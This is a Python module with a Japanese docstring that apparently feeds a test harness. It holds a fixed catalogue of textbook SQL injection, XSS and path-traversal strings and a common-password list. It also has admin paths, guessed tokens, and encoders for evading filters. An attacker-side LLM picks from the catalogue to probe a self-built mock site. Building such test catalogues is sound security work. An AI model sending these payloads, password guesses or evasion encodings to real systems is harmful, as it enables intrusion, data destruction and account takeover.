"""検査用の文字列の固定カタログ。

教科書に載っている形だけを集めた。攻撃側の LLM は、ここから種類を選べるだけで、文字列は作れない。
標的は自作の模擬サイトで、どれも実行されない。外部のホスト名や URL は入れない（テストで確かめる）。
"""

from urllib.parse import quote

SQLI = (
    "' OR '1'='1",
    "' OR 1=1 --",
    "admin' --",
    "' UNION SELECT name, price FROM items --",
    "1; DROP TABLE demo_items --",
    "' AND 1=2 UNION SELECT NULL, NULL --",
    "\" OR \"a\"=\"a",
    "' OR 'x' LIKE 'x",
)
XSS = (
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "\"><script>alert(1)</script>",
    "<body onload=alert(1)>",
    "<iframe src=javascript:alert(1)>",
    "javascript:alert(1)",
)
TRAVERSAL = (
    "../../etc/passwd",
    "../../../etc/hosts",
    "..\\..\\windows\\win.ini",
    "....//....//etc/passwd",
    "../config/app.ini",
    "/etc/passwd",
)
USERNAMES = ("admin", "alice", "bob", "carol")
PASSWORDS = (
    "password", "123456", "qwerty", "letmein", "welcome1", "admin", "abc123",
    "iloveyou", "monkey", "dragon", "sunshine", "football", "master", "trustno1",
)
ADMIN_PAGES = ("/admin/config", "/admin/users", "/admin/backup")
GUESSED_TOKENS = ("", "", "admin", "test", "0000", "null", "guest")
BURST_WORDS = ("lamp", "mug", "scarf", "table", "hose", "poster")


def _mixed_case(text: str) -> str:
    return "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(text))


def _html_entity(text: str) -> str:
    return "".join(f"&#x{ord(c):x};" if c in "<>'\"&;" else c for c in text)


ENCODERS = {
    "plain": lambda text: text,
    "mixed_case": _mixed_case,
    "double_url": lambda text: quote(text, safe=""),  # 送信時にもう一度符号化され、二重になる
    "html_entity": _html_entity,
}
